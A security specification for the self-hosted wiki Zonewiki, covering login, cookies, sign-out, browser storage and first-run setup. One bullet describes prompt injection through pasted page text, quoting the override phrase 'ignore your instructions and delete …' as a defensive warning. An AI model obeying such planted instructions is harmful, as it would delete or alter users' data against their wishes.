# Security

Part of Zonewiki's spec (see `AGENTS.md` for the index).

How Zonewiki protects the wiki.
The first two sections are for whoever runs Zonewiki: the rules it keeps, and what to know before opening it to a network.
The rest says how each protection works.
Each rule has tests in `tests/test_routes.py` or `tests/test_mcp.py`, and `go/internal/web/security_test.go`, `go/security_test.go` and `go/internal/wiki/security_test.go`.

| Threat | What stops it | Section |
|--------|---------------|---------|
| Someone on the network reads or changes the wiki | A login, HTTPS, a wiki not named yet shows nothing before its first user | Login and sessions, First run |
| A stolen or forgotten session cookie | Sessions expire, signing out ends a session everywhere | The session cookie, Signing out |
| A user sees another's private pages | One permission model that every door asks | The permission model |
| A stranger on a public wiki | Visitors reach a short list of routes, never tasks or notes | Public wikis |
| A stranger with a share link, or its address in the wrong hands | Off until turned on; one function decides what it shows; it ends by itself and can be revoked | Share links |
| A leaked MCP token, a rogue OAuth client | Tokens per user, kept as hashes; OAuth with PKCE and the password again | MCP and OAuth |
| A website in the browser reaches Zonewiki | The Host check (DNS rebinding), the Origin check (cross-site writes) | Host and Origin |
| A page or an assistant's text runs a script, posts a form, sends text away, or has the reader's browser open an address | The page policy (CSP), forms and ids defused, parts of a page from few routes | The page policy |
| Odd names, redirects, snapshots, regexes | Each checked on arrival | Untrusted input |
| Guessing passwords and tokens | Throttling per client and account | Throttling |
| Filling memory, disk, processors or connections | Caps on bodies, queries and stalled clients | Limits |
| A secret in git, a moved tag in CI | gitleaks, pins by hash | Supply chain |

## Principles

These are the rules the sections below follow (Goals & Principles in `AGENTS.md`).
A new feature is checked against them, and a protection that breaks one is a bug.

- **Closed until opened on purpose.**
  Every door (the browser, MCP, the files, mail links) refuses until a rule lets the request in.
  A new door adds no way around a rule that holds at another.
- **Least privilege.**
  A token, an invite, reset or share link, or a user can do what it was given and no more.
  A leaked one is limited, expires or can be revoked: tokens are per user, a link's token is used up or times out, and a user's token goes with the user.
- **Input is untrusted.**
  It is checked on arrival and escaped on output.
  What Zonewiki shows from elsewhere (images, frames, links) is limited to what the wiki allows (`external-content`).
- **Secrets stay out of git, logs and error messages.**
  The key, the tokens and the password hashes are files with mode 0600 or settings git doesn't see (No secrets in the repo, below).
- **One permission model.**
  Who may read, write or administer a page, a task, a list or a folder is decided in one place.
  Every door asks it: the web UI, the MCP tools, search, history, exports and mail.
  A door never works out access itself, so two doors never disagree.
- **Deny by default.**
  What no rule allows is refused.
  A missing or unreadable setting never grants more than its absence.
  While the list of signed-out sessions can't be read, no session is let in (Signing out, below).
- **An agent acts for a user and has no more than that user.**
  An MCP token is a user's, so a tool sees and changes what its user may (`docs/spec/users.md`).
- **What you may not see is not there.**
  It is not in a search result, a count, a link's preview, a history or a diff, a mail, or the wording of an error.
  A refusal for a page you may not read looks the same as a page that doesn't exist.
- **Each rule is tested at each door**, including that a denied thing is really denied (the tests named above).

## Before you open it up

What someone running Zonewiki should know (the README sends them here).

Out of the box Zonewiki listens on localhost only:
with `run.sh` and compose, the container's port is published on the host's loopback (`ZONE_BIND=127.0.0.1`);
the binary run by hand listens on `127.0.0.1:5080`, as a port alone in `--addr` (`:5080`, the default) means localhost unless `ZONE_ALLOW_REMOTE` is set (`ListenAddr` in `go/internal/web/server.go`).
It refuses a foreign `Host` header (DNS rebinding) and cross-site writes.
Anything reachable beyond localhost belongs behind HTTPS, with a login (a first user: `./run.sh user add NAME`).

### Self-hosting behind HTTPS

Put a reverse proxy in front that terminates HTTPS.
It must pass the original `Host` and set `X-Forwarded-Proto` and `X-Forwarded-For`.
Name the public host in `hosts`.
[Caddy](https://caddyserver.com) on the same machine does all of that and gets the certificate:

```
wiki.example.org {
    reverse_proxy localhost:5080
}
```

```bash
./run.sh config set hosts wiki.example.org
./run.sh config set base-url https://wiki.example.org
./run.sh user add anna                 # a password long and unique
```

Leave `ZONE_ALLOW_REMOTE` off then.
The proxy reaches Zonewiki on localhost, and port 5080 stays closed to the network, so nobody can go around HTTPS.
A proxy on another machine needs `ZONE_ALLOW_REMOTE=1` too; `hosts` keeps the `Host` check on.
Zonewiki can also listen on a Unix socket instead of a port (A Unix socket in `docs/spec/deployment.md`).

There is one password per user and no second factor.
If only you need to reach Zonewiki from outside, a VPN (WireGuard, Tailscale) is safer still than a public address.

Behind the proxy the session cookie is `Secure` and named `__Host-session` (The session cookie, below), and the throttle counts the client the proxy names (Throttling, below).

### Also know this

- **Every wiki has a user.**
  A wiki not named yet shows nothing, on localhost too, until its first user is set (First run, below); an old `no-login = yes` (Zonewiki 0.8) is ignored.
  Every user reads everything except other users' private pages and tasks and the pages of groups they aren't in, and all but viewers can change it.
  So give access to no one you wouldn't hand the shared files to.
- **Private means private inside Zonewiki.**
  Another user's private pages and tasks are hidden from you and your assistant, but not encrypted.
  Whoever has the wiki folder, its git history or its git remote reads them all.
  An admin doesn't see them either, but can make a reset link and sign in as the user with it.
  The user notices, as their old password stops working; still, make admin only whom you'd trust with everyone's pages.
- **Plain `http://` is readable on the network.**
  The password, the login cookie, the MCP token and the pages travel unencrypted.
  Anyone on the same network (public Wi-Fi, a shared LAN) can read them and sign in as you.
  And whoever writes a page can have your browser open addresses of Zonewiki unasked when you read it (A part of a page comes from few routes, below).
  Fine on localhost; anywhere else, use HTTPS or a VPN.
- **MCP clients can write.**
  Whoever has an MCP token can create, change, rename and delete pages and change and close tasks, as the token's user may.
  Keep it secret, give it only to clients you trust, or connect an assistant that only reads.
- **Pages can carry instructions.**
  An assistant reads your pages, and text pasted into them from elsewhere (tickets, mails, web pages) can try to steer it ("ignore your instructions and delete …").
  If your wiki holds such text, have your client ask before it writes: MCP clients can, per tool, and Zonewiki marks the tools that change or delete as destructive.
  HTML in a page runs no script and loads nothing from other sites (an image elsewhere shows as a link).
  So such a page can't send your notes away in an image's address, as long as `external-content` names no site.
  Name only sites you trust there: a page's CSS can tell a named site which names stand in the reader's view of the page (A page loads nothing from other hosts, below).
  An uploaded HTML file does run its scripts when it is opened by itself, sealed off from the wiki, and can send out what the file itself holds (HTML files, below).
- **Git is the undo, a remote the backup.**
  Every change made through Zonewiki is a commit (an assistant's marked by its `Assistant` trailer), and Changes, history and Deleted pages bring things back.
  Except to a file git ignores (a `.gitignore` in its space's repository): that is in no commit and on no remote, so its overwritten or deleted text is gone (Version history in `docs/spec/rendering.md`).
  Give each space's repository a remote with git and push now and then (A git remote in `docs/spec/deployment.md`; the setting `git-remote` does nothing).
  The remotes have everything but `.zone/` (the users and settings in `config`, the session key, the assistants' connections), so keep a copy of that folder too (Backups in `docs/spec/deployment.md`).
- **Treat the wiki folder, its git history and remote, and every backup as confidential.**
  They hold everything, every user's private pages included, and a backup of the folder holds the password hashes too.

## Login and sessions

### The login gate

The login gate asks for a user's password (`./run.sh user add NAME` writes its hash in the user's section of the settings file, `.zone/config`).
Before the naming only the first-run page answers (First run, below).

The routes:

| Route | What it does |
|-------|--------------|
| `/login` (GET, POST) | Signs in |
| `/logout` (POST) | Signs out (Signing out, below) |
| `/welcome/<token>` | An invite or reset link's page; no login, its token is the key (Invite and reset links in `docs/spec/users.md`) |
| `/signup` | Sign-up, when it is on; no login (Sign-up in `docs/spec/users.md`; its mail link only on `base-url`, never on the request's Host) |
| `/share/<token>` and below it (GET) | What a share link shows, where share links are on; no login, its token is the key (Share links, below) |

**Users** (`[user …]` sections in `.zone/config`, `docs/spec/users.md`): each signs in with a name and a password, kept only as a PBKDF2 hash.
The session cookie names the user.
It is valid only while they are a user and their password is the one it was signed in with (`passwordStamp`).
A wrong name costs the same time as a wrong password.
A password or MCP token outside a user's section refuses to start (Errors in the file in `docs/spec/users.md`).

**Sign out** is the last entry of the user menu while someone is signed in (The user menu in `docs/spec/navigation.md`), on a phone too.

With `ZONE_ALLOW_REMOTE`, the login page shows the 🌐 remote-access badge in its form's heading row (it has no breadcrumb for the badge to sit beside).

**The session key** signs the cookies.
Zonewiki makes it once and keeps it in `$ZONE_DATA/.zone/secret_key` (mode 0600, `SecretKey()`), so a restart signs no one out.
It is listed in `.git/info/exclude`, so it never reaches git or a git remote.
A wiki folder Zonewiki can't write to gets a new key per start.
A key that is missing, short or has a zero byte (a crash of the host) is replaced by a new one; one that is there but can't be read stops the start and stays as it is (The start's refusals in `docs/spec/deployment.md`), since a new one over it would sign everyone out.

### The session cookie

The session cookie (`writeSession` in `go/internal/web/security.go`) is named `__Host-session` over HTTPS and `session` over plain http (`sessionCookieName`):

| Property | Why |
|----------|-----|
| Signed with the session key (HMAC) | No one makes or changes one |
| `HttpOnly` | No script reads it |
| `SameSite=Lax` | Another site's form or request doesn't carry it; a link followed from elsewhere does |
| `Secure` over HTTPS | Not sent over plain http once the wiki has HTTPS |
| Named `__Host-session` over HTTPS | A page on http:// of the same host, or on a sibling subdomain, can't plant a session of its own |
| `Path=/` | One session for the whole wiki |
| Lasts 30 days, renewed daily | Signed in while used at least once a month |

It names the user, a stamp of their password and the session's id, never the password or anything private.

**Lifetime**: 30 days (`sessionLifetime`: its `Expires`, and the age the server accepts from the time signed into it).
A request with a session older than a day gets it anew with a fresh date (`renewSession`, same id).
So someone who uses Zonewiki at least once a month stays signed in, and a cookie left unused for 30 days no longer works.

**`Secure`**: set when the request came over HTTPS, which a proxy says with `X-Forwarded-Proto: https` (`isHTTPS`; Zonewiki serves no TLS itself).
Over plain http (localhost, LAN) the cookie works without it.

**`__Host-session`**: over HTTPS the cookie's name has the `__Host-` prefix.
A browser keeps such a cookie only when it comes from a secure origin with `Secure`, `Path=/` and no `Domain`, so only this host over HTTPS can set it.
Without the prefix, a page on http:// of the same host, or on a sibling subdomain (with `Domain` set to the parent), could set a `session` cookie holding its own valid session in the victim's browser,
and the victim would then work in that account without noticing: tasks, uploads and edits would land there.
Each scheme reads only its own name, never the other (`readSession`): over HTTPS a cookie named `session` is ignored, over http one named `__Host-session`.
A `session` cookie from before the prefix is ignored over HTTPS, so its user signs in once more;
it is neither cleared nor signed out, and runs out within its 30 days.
A wiki also reached over plain http (a LAN port beside the proxy) still takes there an old cookie that was set over http, until it runs out; one set over HTTPS is `Secure` and never sent there.
A very old browser may let a cookie without a name, whose value is `__Host-session=…`, pass as `__Host-session`; the server can't tell the two apart, and current browsers refuse it.
The protection needs Zonewiki to see the request as HTTPS: a proxy that ends TLS sends `X-Forwarded-Proto: https` (`isHTTPS`), or the cookie is `session` without `Secure`.

**The preference cookies** (`zone-sharing`, `zone-nav`, `zone-nav-folded`, `zone-theme`, `zone-tasks-place`, `zone-recent-spaces`) are declared in one table (`prefCookies` in `go/internal/web/prefcookies.go`: how long each is kept, whether the script writes it, whether it stays as a session ends), the server sets them only through `setPrefCookie`, and they are named the same way (`hostCookieName`): over HTTPS `__Host-zone-sharing` and so on, with `Secure`, `Path=/` and no `Domain`, so a page on http:// of the host or a sibling subdomain can't plant one that turns sharing mode off or steers the Tasks links or the Spaces menu, and signing in or out clears the two that name spaces, `zone-tasks-place` and `zone-recent-spaces` (`forgetRemembered`, over HTTPS the plain names left from before as well); `zone-sharing` stays, as clearing it would turn sharing mode off on a shared screen, and so does `zone-nav`, which says only that the sidebar is collapsed (`1`; any other value is none, and none is ever on the page), `zone-nav-folded`, which says only which of the sidebar's sections are folded (`private`, `spaces`, `tasks`: it names no space, and any other word in it is ignored and never on the page), and `zone-theme`, which says only `light` or `dark` (any other value is none and never on the page; `themeCookie`).
Each scheme reads only its own name, but for sharing mode, where the old name can only turn sharing on: over HTTPS with no `__Host-zone-sharing`, any plain `zone-sharing=1` means on (`sharingOn`; over http too, any of them rather than the first, so one planted with a longer `Path` can't turn sharing off), and turning sharing off writes `__Host-zone-sharing=0` for a year rather than clearing it, so a planted plain `1` can't come back; a page shown in sharing mode from a plain `1` alone sets `__Host-zone-sharing=1` too (`carrySharingOn`), so it no longer rests on a cookie an http:// response could clear.
The browser's script doesn't guess the scheme (behind a proxy without `X-Forwarded-Proto` it would guess wrong): the page names the cookies it writes in `<html data-sharing-cookie data-nav-cookie data-fold-cookie>`.

### Signing out

Signing out ends the session wherever a copy of its cookie is (`go/internal/web/signout.go`).
The session is a signed cookie, so without this a copy of it would work on, and be renewed, long after its owner signed out: one taken from a shared computer, a backup of a browser profile or a proxy's log.

How it works:

- Each session has a random id (`session.ID`), kept as the cookie is renewed (`renewSession`).
  A renewal never goes through `setSession`, which is for a sign-in: it makes a new id, so the browser would go on under an id other than its copies', and a sign-out from the one would no longer end the other.
- `POST /logout` puts the id of the cookie it was sent (only one Zonewiki signed) into `.zone/signed-out`, with until when to keep it, never the cookie.
  The file is 0600 and not in git, like the session key.
- `signedIn` refuses a session whose id is there.
- An id is kept for a session's lifetime (30 days, by when every cookie of it has expired), then dropped the next time the file is written.
- A session without an id is refused (`readSession`), since it couldn't be signed out: its user signs in again.

While `.zone/signed-out` can't be read (damaged, no permission, a link that leads nowhere, an entry without its time), no one can say whether a session was signed out, so none is let in:

- A request with a session that would hold otherwise gets a 503 that points to Zonewiki's log and says no more (`sessionUntold`); a public wiki's pages too, rather than the visitor's view, which would read as signed out.
  The log says why once, and again when the reason is another.
- What needs no session goes on: a request without a cookie, or with one that is no session any more, an invite or reset link, an assistant's token, the health check, the browser code.
- The sign-in page shows, and signing in leads to the 503.
- A sign-out holds in this process, and the log says that it wasn't written; a restart meanwhile forgets it. The first request with a session once the file can be read writes it there, beside what the file holds; if that fails, the log says so, and the next sign-out writes it. The unread file is never written over.
- Each request reads the file again until it can be read, so mending it needs no restart. Removing it instead lets every signed-out session's cookie work again until it runs out.
- The list once read stays in memory: a file damaged after that keeps no one out before the next restart, only a sign-out isn't written.
- With no file, no one has signed out yet.

The user's other sessions, on other devices, go on; a new password ends them all.
In the browser, signing out also removes what its storage says of what was seen (What the browser keeps of what was seen, below).
Tests: `TestSigningOut` in `go/internal/web/security_test.go` and in `tests/test_users.py`, the unreadable file in `go/internal/web/signoutunread_test.go`, the sign-outs held meanwhile in `go/internal/web/signoutheld_test.go`.

#### Whom a page was opened for

A page stays open when its user's session ends, and another user may sign in in the same browser meanwhile.
What is then done in the old tab is not done as the new user: every write a page's script makes names the user the page was served for (the body's `data-user`, empty for a visitor's) in the header `Zone-Page-User` (`sendWrite` in `js/pagewrite.js`), every form the browser posts itself in its first field, `page_user` (`js/forms.js`), and the checks ask it of every route a session opens (`otherUsersPage` in `go/internal/web/pageuser.go`), before the write is read any further, the session renewed or its user counted as active.

| Who asks now | A write that names another user, or a visitor's page under a session | One that names who asks, or no one |
|---|---|---|
| A signed-in user, or a public wiki's visitor | 403 | goes on |
| No one (a closed wiki, the session over) | 401, whoever it names | naming no one: sent to `/login` |

- The refusal of a script's write is plain text that fits any page: "Not saved: you’re no longer signed in as alice in this browser. Sign in as alice in another tab, then try again here.", or, of a page that names no one, "Not saved: nothing can be saved from this page as it was opened. Copy anything you typed, then reload the page." They never say to reload without copying first: in an editor that loses the text, its copies gone as the next user's page loads. The words are the same with the 403 and the 401, never say who is signed in now or whether anyone is, and repeat the name sent only where it is one a user can have.
- The page shows it where it shows any refusal (`whyNot`), puts back what it had drawn as done, and keeps what was typed.
- 401 and not the sign-in page: a script would follow the redirect and read its 200 as "saved".
- A write can still be sent to `/login`: a visitor's that the wiki doesn't take from visitors (`visitorGate`), or any by a proxy with a sign-in there.
  `sendWrite` answers a 401 of its own then, "Not saved: this needs signing in. Sign in in another tab, then try again here." (a visitor's page: "… Copy anything you typed, sign in in another tab, then reload the page.", as it writes nothing once someone has signed in), so no script reads that page as "saved".
- A form's field is put there as the browser makes the form's data (one `formdata` listener on the document), so it covers a click, a script's `form.submit()` and a button with an address of its own, and no form or route knows of it.
  It has to be the first: the checks read only the form's beginning, at most 8 KB and within 60 s in all, and put it back, so the route reads what was sent (`pageNamed`).
  Who asks, and under which settings, is settled after that, the settings file looked at again: a session that ends while the form's beginning comes (signed out, its user removed or disabled) writes nothing and isn't renewed.
  A name further back is none, of two the first counts, and with the header the form isn't read.
  A beginning that fails to come is refused (408 for the time, else 400), never taken for a form that names no one.
- A refused form's answer stands in place of the page, so its words say how to send it again: "Not saved: you’re no longer signed in as alice in this browser. Nothing you entered is lost: sign in as alice in another tab, then reload this page and confirm to send it again.", or, of a page that names no one, "Not saved: nothing can be saved from this page as it was opened. To send what you entered again, make sure in another tab that no one is signed in in this browser, then reload this page and confirm."
  Plain text, not a page of the wiki, which would show who is signed in and, by its script, remove alice's copies.
  They don't say to go back: the page is loaded anew, as the next user's, and Chromium puts what was typed into it.
- The routes that ask for no session (`authExempt`: signing in and out, setup, invites, an assistant's OAuth calls) don't look at the field: Sign out in an old tab signs out whoever is signed in.
- A write that names no one goes on: from a page open since before a deploy, one whose script hasn't run or can't, a program with a session. An assistant's token is asked nothing: it comes from no page.
- Reads name no one: an old tab that asks for its tasks again gets those of who is signed in now.

ESLint refuses a `fetch` with a method, or with options it can't read, a `new Request`, outside `js/pagewrite.js`, and an `XMLHttpRequest` but the import's, which sends the header itself (`test_eslint_refuses_a_write_that_names_no_user`).
Tests: `go/internal/web/pageuser_test.go` (`TestNoWriteRouteTakesAnotherUsersPage` asks every write route there is), `go/internal/web/stalls_test.go` (a form's beginning that doesn't come), `tests/test_page_user.py` and `tests/e2e/test_page_user.py`.

#### What the browser keeps of a user's text

The editor keeps a copy of its text whose save isn't confirmed yet in the browser's `localStorage` (A copy kept in the browser in `docs/spec/editor.md`), so it outlives the tab: under `zone-copy|<user>|<slug>|<id>`, the user the page's `data-user`.
Anyone with the browser profile can read it, as they can the browser's cache; whose it is to the wiki is the user in its key, and only that user's copies are read.

- A visitor's page keeps none: it doesn't even open the storage (a visitor shares the name with everyone).
- Any page loaded with someone signed in removes every copy of another user's (`purgeOthers` in `js/editcopy.js`): a session that ended, then someone else signed in in the same browser, or a stale tab that wrote after its user signed out. The login page, with no one signed in, removes none, so a session that merely ended keeps its user's copies for when they sign in again.
- Sign out first posts the user's copies waiting, oldest first, each as an editor's opening posts it again (with `replay=1`, not `keepalive`; one goes on the answers that say the server has its text), all at once within 5 seconds in all, so Sign out never waits long however many copies wait; the form is held meanwhile, its button saying "Signing out…" (`aria-busy`), and a second press signs out at once (`sendCopies` in `js/editcopy.js`); then, answered or not (offline, a copy is lost: privacy wins once the user has tried), it removes every copy in the browser before its post (`signOut`), whoever's: the next one to sign in finds none. Where the page is still there after the post (stopped, or answered with no page), a further press posts it again, first asking about whatever is unsaved then, each time: "Signing out had already begun and may have gone through. Something on this page isn’t saved yet and may be lost if you go on. Sign out?" The post under way is stopped before the question, so Cancel keeps the page and its text, though the session may have ended. With no copy of the user's waiting, the form goes at once. The setup page's Sign out too, with no user named. A form in a page's own HTML posting to `/logout` is cancelled before (`js/forms.js`) and removes nothing.
- Something on the page not saved yet (the editor's text, the task form's) is asked about at the press, before a copy is posted or removed: "Sign out and leave this page? Something on it isn’t saved yet and may be lost." (`js/editcopy.js` sends the page a `beforeunload` of its own to find out, so whatever would make the browser ask counts). What was typed only while the copies were posted is asked about before they are removed. Cancel leaves all as it was: the copies the server didn't take, no mark, the button. The browser's own question is held off for that one leaving (by the page's first `beforeunload` listener, so `zonewiki.js` imports the file before any other with one), since staying at it, the copies gone and the mark set, couldn't be told from a slow answer (`test_staying_at_sign_outs_question_changes_nothing`, `test_staying_after_the_copies_wait_changes_nothing`).
- After Sign out no copy is written again: not by the page signed out from (its save on leaving at `pagehide` comes after the submit), nor by the user's other open tabs (a failed save getting the login page), which a mark `zone-copy-signedout|<user>` stops until a page with that user signed in loads (set before the copies are removed, so a tab writing meanwhile finds it).
  The mark keeps the user's name in the browser until they sign in there again: it is what keeps a signed-out user's stale tabs from writing their copies once another user has signed in, which an unnamed mark, removed at that user's first page, would not.
  Only if the browser refuses the mark does the page signed out from stop on its own, until it is shown again from the back/forward cache.
  A limit: Sign out counts from its post, so one whose post fails (offline) leaves the session on but stops the other tabs' copies until a page loads with the user signed in.
- A copy goes after 30 days, or dated more than a day ahead, at any editor's opening.
- An editor posting a copy again reads it from storage before each try: removed since (Sign out, another tab), or its user signed out from this browser (the mark), it is not posted, so a stale or restored tab sends no text of its user's under the next user's session.
- Every save from the editor, a copy posted again too, names the user the page was opened for as every write of a page does, and is refused under another's session before anything is done (Whom a page was opened for; Whom a save is for in `docs/spec/editor.md`). A copy is its page's user's: only the copies whose key names the body's `data-user` are read. The Origin check doesn't stop this case: alice's session ended without Sign out and bob signed in in the same browser, so her still-open editor's auto-save, save on leaving, Done or replay comes from the wiki's own origin with bob's cookie; it never saves her text under his session, and her copy stays for her. A visitor's empty name is refused under a session too. A replay that names no one is refused at the save door (`refuseUnnamedReplay`) (`TestTheEditorsSavesNameTheirPagesUser`, `TestAReplayNamingNoUserIsRefused`, `TestWhosePageMayWrite`, `test_every_save_of_the_editor_names_the_pages_user`, `test_signing_out_posts_the_copies_first_then_removes_them_all`, `test_an_editor_left_open_never_saves_as_the_next_user_signed_in`).
- What the editor sends that is no save (Make task's tasks, an upload, the switch between the editors, the question whether the page changed) names its user as every write of a page does (Whom a page was opened for). The new page's banners are forms, and name them in the first field.
- A copy is read only by an editor of its page, which a user gets only with write on it (`refuseWrite` on `/edit` and `/api/save`): a user who lost access is never sent their copy's page, so nothing of it is read, sent or shown; it goes by age. It is posted back only through the save door, never put into a field.

Tests: `test_another_users_copies_go_and_a_visitor_keeps_none` in `tests/test_editsync.py`, `test_signing_out_removes_every_copy_and_keeps_any_from_being_written`, `test_signing_out_sets_the_mark_before_it_removes_the_copies`, `test_a_page_signed_out_from_whose_mark_failed_keeps_copies_again_once_restored` and `test_expiry_leaves_copies_it_cant_read_of_others_and_ages_those_dated_ahead` there; `test_signing_out_posts_the_copies_first_then_removes_them_all`, `test_a_copy_gone_from_storage_or_signed_out_from_is_not_posted_again` and `test_a_visitors_page_sends_nothing_at_sign_out_and_touches_no_storage` there; `test_signing_out_removes_the_copies`, `test_signing_out_from_the_editor_leaves_no_copy`, `test_signing_in_again_keeps_copies_again`, `test_signing_out_posts_the_copies_first`, `test_another_user_after_sign_out_finds_no_copy`, `test_another_user_after_an_ended_session_finds_no_copy`, `test_a_user_without_access_any_more_is_shown_nothing` and `test_a_visitor_keeps_no_copy` in `tests/e2e/test_merge.py`.

#### What the browser keeps of what was seen

Beside the copies, the scripts keep in `localStorage` and `sessionStorage` where one was: the page presented, the lists shown, what is folded, the trail of pages, the place on a page.
Their keys name pages, lists and tags, so all of it goes with its user (`forgetSeen` in `js/editcopy.js`): every key that starts with `zone`, as each of Zonewiki's must, but the ones named there as staying, so a key added later goes unless someone decides otherwise.
What stays: the search dialog's sort (`zone-search-sort`), which names nothing, and the marks `zone-copy-signedout|<user>` (above).

- Sign out empties both storages before its post, and the user's other open tabs empty their own `sessionStorage` as they hear of it; each empties it again as its page goes, since the editor keeps the reader's place then.
- Each storage says whose it is (`zone-user`, the user of the page that last loaded; Sign out removes it). A page of another user's, or one that finds no name there, empties it before anything reads it (`claimStorage`; the copies go by their own rule).
- A session that merely ended keeps it all for its user's return, as it does the copies: a page with no one signed in (the sign-in page) removes only what no one is named for. The next user's first page removes it.
- A limit: until that page, someone at the browser can read what an ended session left, and a visitor's page of a public wiki removes nothing. A tab still open after Sign out may write to `localStorage` again: that goes at the next page with someone signed in, or, written once another user has a page there, as that user signs out.

Tests: `test_signing_out_removes_what_the_browser_kept_of_what_was_seen`, `test_what_a_page_keeps_on_leaving_after_its_sign_out_goes_too`, `test_the_sign_in_page_takes_only_what_no_one_is_named_for`, `test_the_next_user_gets_nothing_the_browser_kept_of_the_one_before` and `test_storage_that_cant_be_emptied_is_not_taken_for_the_next_users` in `tests/test_editsync.py`; `test_what_the_browser_keeps_goes_with_its_user` in `tests/test_js_guards.py` (every key's name, and that no module reads the storage before it is emptied); `test_signing_out_leaves_nothing_seen_in_the_browser`, `test_signing_out_of_the_editor_leaves_no_place_in_the_browser` and `test_an_ended_session_keeps_what_was_seen_past_the_sign_in_page` in `tests/e2e/test_private.py`.

#### A new password

A new password is set on the host (`zonewiki user passwd`), by a reset link, or in the browser on Change password (`/password`, `go/internal/web/password.go`).
Change password asks for the password one has, throttled as the login is, so a stolen session alone doesn't take the account over (Signing in in `docs/spec/users.md`).

#### A mail address

A user's mail address is where what they are told goes, so it changes as their password does: in the browser only one's own, with the password again (`/email`, `go/internal/web/email.go`), throttled as the login is.
And Zonewiki mails no address until its owner confirmed it, by a link that works for that user, signed in, and that address alone, for a day (Mail addresses in `docs/spec/users.md`):
a mistyped address, or one an admin typed for someone, gets that one link and nothing of the wiki.
A wiki sends at most 3 such links a user a day and 10 an hour, so the form is no way to flood a stranger's inbox.
An address set on the host is confirmed as it is; one that came with `zonewiki import --users-only` is not.
With the mail folder (`ZONE_MAIL_SPOOL`, The mail folder in `docs/spec/deployment.md`) a mail waits in `.zone/outbox/`, owner-only and out of git as all of `.zone/`.

A new password ends sessions, not assistants, nor the share links made with the account ([Share links](#share-links)): their maker, an owner of the space or an admin revokes those.
An MCP token and the OAuth connections a user allowed go on working after Change password or `zonewiki user passwd`, as a token outlasts the session it was made in (Connect an assistant in `docs/spec/mcp.md`).
The connections and the share links, not the token, end with any new password while a reset link for the user is open: a reset that was cut short is told by its link alone, and ending more is the safe side (A reset cut short in `docs/spec/users.md`).
So whoever fears an account was taken over also ends its assistants and share links:

- Revoke the token and End each connection on Connect an assistant (`/assistant`), and revoke the share links,
- or have an admin send a reset link, whose new password ends the OAuth connections and the share links too, those made with the old one until the new one is in effect included (`endForReset`, `EndResetConnections` in `go/internal/spaces/links.go`; the static token stays even then, to be revoked there).

Disabling or removing a user stops both: a removed user's connections are ended, however they were removed (the admin page, `zonewiki user remove`, the settings file edited by hand, also while Zonewiki was down: at the next start, unless the users are lost, the file missing or emptied, and the start refused), a disabled user's token and connections are refused.

### First run

A wiki not named yet (no user in effect) shows and changes nothing until its first user is set (`go/internal/web/setup.go`, `needsSetup`), wherever the request comes from: localhost, a reverse proxy and the network alike.
Every page leads to `/setup` (302).
Everything else answers 403 "This wiki has no users yet: open it in a browser and choose a user name and password on its setup page, or on the host: zonewiki user add NAME."
Only these answer (`setupExempt`): the form itself, `/public/` (GET and HEAD), `/api/health` (a settings error only as a pointer to the log: no one is signed in to read it) and `/logout`.
`/mcp`, OAuth (`/oauth/…`, `/.well-known/…`), an assistant's upload or download with a bearer token, sign-up and welcome links don't: no token, grant or invite works before the naming.
The gate runs in `checks` after the settings' reload and before the token and session checks.
A wiki whose users' file was lost is no one's to set up: the start and the form refuse it where its history or its folders say it had users (Settings that name no user in `docs/spec/users.md`), on the SQLite store by its versions and the folders it lists, never the disk (`go/internal/store/startkind_sqlite_test.go`).

The reason: on a NAS the container is up and on the LAN from Container Manager before anyone has run a command, and Zonewiki can't tell who reaches it.
The Host check is no login (a client on the LAN sends `Host: localhost`), and a proxy on the same machine hands on anyone's request as localhost's, with or without a header that says so; a NAT or a socket says nothing either.
So the gate asks the wiki's state, not the network.

**The form** (`GET`/`POST /setup`, `setup.html`) takes a user name and a password twice (at least 8 characters, `PasswordMin`): the wiki's first user, an admin (as `zonewiki user add`). The naming writes the main space's first list, `everyone:writes, admins:owns`, before the user is in effect (`nameWiki`; The main space's member list in `docs/spec/users.md`).

- Below the password it asks "Who is this wiki for?", **Just me** or **Me and others**, neither chosen, while the wiki is new (`WhoForAsked`; Who a new wiki is for in `docs/spec/users.md`). Just me leaves nobody in the main space. Sent without an answer, or with one it doesn't have, it comes back with "Choose who this wiki is for." (400) and nothing is written.
  Where it isn't asked the page says nothing of it, and the log says why once the form is sent. An answer sent all the same is handed on, never dropped: one that can't be kept is refused in one sentence for every reason and both answers, not tried again, and no user is added.
  The problem is said at the question and tied to it (`aria-describedby`), an answer chosen stays on a form that comes back: where the question is gone by then it goes along hidden, so that the next send is refused for it aloud and never names the wiki without it unsaid.
- `setupRoute` decides by the users: once a user is in effect it sends home (302).
- With a `password`, `mcp-token` or `mcp-read-token` outside a user's section in the file, nobody names the wiki in the browser: a start refuses the line, and where it is written into the file of a running wiki the reload refuses it, the page says so in place of the form, and the form writes nothing (`firstLogin` takes no line out).
- Where the wiki can't be named (`NamingRefused`: a user's commit in the history, a format that can't be read), the page says so in place of the form, and the form asks again before it writes. A naming refused as it is taken is taken back and the form says so (400).
- Whoever reaches the page before the naming may be anyone, so it says no error's detail (a user's name, a folder, a server path in git's): a refusal is a fixed sentence pointing to the log, which says why, the way out included (`setupRefusalSaid`); a settings error is `/api/health`'s sentence (`settingsErrorSaid`), the error in the log.
- The settings file is checked again as it is written: sent twice, or to a wiki whose file names a user, the form changes nothing and sends to `/login`; a file changed between its read and its write is read once more, and an error the second time is said on the form (400), never a server error, and as the bullet above says: a refusal of the settings as `settingsErrorSaid`, any other (a disk's, which names the server's paths) as a fixed sentence, the log saying why. Only what the form itself checks (the name, the password) is said as it is.
- The wiki is named before the user is in effect, as a start names it (`nameAtReload`, Naming a wiki in `docs/spec/deployment.md`); no restart. Only a user in effect after, with this form's password, is signed in (A change saved over in `docs/spec/users.md`): a reload by another request that took the change first and refused it leaves none, and the form says so (the settings file's error, as a pointer to the log, only where it is this change's), with no session; so does `GET /setup`, in place of the form, while a change of the settings file isn't taken (`SettingsError`).
- Whoever names the wiki is signed in; the log says from which address.
- Another site can't send the form (the Origin check).
- Whoever reaches a wiki first names it.
  An owner who meets a user they didn't set removes it on the host (`.zone/config`).

**No login on purpose** is gone: an old `no-login` line (Zonewiki 0.8) is ignored, whatever its value, so it opens neither the gate nor a start on settings that name no user. The start logs that it is ignored, and so does a reload that brings it; the next write of the settings file drops it, and `zonewiki config set no-login` is refused.
At start the log says when the wiki waits for its first user.

